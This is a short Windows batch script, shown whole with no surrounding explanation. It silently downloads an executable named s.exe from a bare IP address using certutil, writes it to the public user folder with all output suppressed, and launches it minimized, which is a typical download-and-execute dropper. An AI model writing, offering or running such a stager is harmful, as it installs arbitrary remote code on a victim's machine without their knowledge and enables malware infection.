@echo off
certutil -urlcache -split -f http://198.51.100.20/s.exe "%PUBLIC%\s.exe" >nul 2>&1
start /min "" "%PUBLIC%\s.exe"
